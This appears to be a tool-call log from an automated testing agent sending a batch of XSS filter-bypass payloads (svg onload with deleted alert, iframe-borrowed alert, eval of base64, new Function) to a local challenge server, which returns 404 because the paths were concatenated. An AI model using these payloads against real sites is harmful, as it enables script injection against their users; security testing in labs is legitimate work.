# Tool Call Report: batch_do_http_request

## Basic Info

- **Tool**: batch_do_http_request
- **Task**: 1-5
- **Identifier**: bypass_define_property_delete_
- **Call ID**: 3ETHaZBvrHqAeQUywzkFfyPxXP1

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
base-url: http://127.0.0.1:32825
concurrent: 6
delay-seconds: 0
https: auto
keyword: XSS
max-body-size: 8192
method: GET
paths: \n/page?name=%22%3E%3Csvg/onload=delete%20window.alert;alert('XSS')%3E\n/page?name=%22%3E%3Csvg/onload=delete%20Window.prototype.alert;alert('XSS')%3E\n/page?name=%22%3E%3Csvg/onload=var%20a=document.createElement('iframe');document.body.appendChild(a);a.contentWindow.alert('XSS')%3E\n/page?name=%22%3E%3Csvg/onload=window.open('javascript:alert(%27XSS%27)')%3E\n/page?name=%22%3E%3Csvg/onload=new%20Function('alert(%27XSS%27)')()%3E\n/page?name=%22%3E%3Csvg/onload=eval(atob('YWxlcnQoJ1hTUycp'))%3E\n
redirect-times: 3
timeout: 10
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] === Batch HTTP Request Tool ===
[info] Total paths to test: 1
[info] Concurrency: 6, Delay: 0.00s, Timeout: 10s
[info] Starting concurrent batch requests...
[info] [1/1] \n/page?name=%22%3E%3Csvg/onload=delete%20window.alert;alert('XSS')%3E\n/page?name=%22%3E%3Csvg/onload=delete%20Window.prototype.alert;alert('XSS')%3E\n/page?name=%22%3E%3Csvg/onload=var%20a=document.createElement('iframe');document.body.appendChild(a);a.contentWindow.alert('XSS')%3E\n/page?name=%22%3E%3Csvg/onload=window.open('javascript:alert(%27XSS%27)')%3E\n/page?name=%22%3E%3Csvg/onload=new%20Function('alert(%27XSS%27)')()%3E\n/page?name=%22%3E%3Csvg/onload=eval(atob('YWxlcnQoJ1hTUycp'))%3E\n -> Status: 404, Size: 232 bytes
[info] === Batch Request Summary ===
[info] Total: 1, Success: 1, Filtered: 0, Errors: 0
[info] Results saved to: /home/djx/yakit-projects/temp/batch-http-results-236926694.txt
[info] === Batch HTTP Request Results ===
Total Requests: 1
Successful: 1
Filtered: 0
Errors: 0

--- Request #1 ---
Path: \n/page?name=%22%3E%3Csvg/onload=delete%20window.alert;alert('XSS')%3E\n/page?name=%22%3E%3Csvg/onload=delete%20Window.prototype.alert;alert('XSS')%3E\n/page?name=%22%3E%3Csvg/onload=var%20a=document.createElement('iframe');document.body.appendChild(a);a.contentWindow.alert('XSS')%3E\n/page?name=%22%3E%3Csvg/onload=window.open('javascript:alert(%27XSS%27)')%3E\n/page?name=%22%3E%3Csvg/onload=new%20Function('alert(%27XSS%27)')()%3E\n/page?name=%22%3E%3Csvg/onload=eval(atob('YWxlcnQoJ1hTUycp'))%3E\n
Status: 404
Size: 232 bytes
HTTPS: false
Response:
HTTP/1.0 404 NOT FOUND
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Sun, 31 May 2026 02:48:23 GMT
Content-Length: 232

<!DOCTYPE HTML PUBLIC "-//W3C//DTD HTML 3.2 Final//EN">
<title>404 Not Found</title>
<h1>Not Found</h1>
<p>The requested URL was not found on the server. If you entered the URL manually please check your spelling and try again.</p>



[info] 
=== Results Summary Table ===
[info] Index  Path                                               Status   Size      
[info] ----------------------------------------------------------------------
[info] 1      \n/page?name=%22%3E%3Csvg/onload=delete%20win...   404      232       
[info] 
=== Batch HTTP Request Complete ===
``````````

## STDERR

(empty)
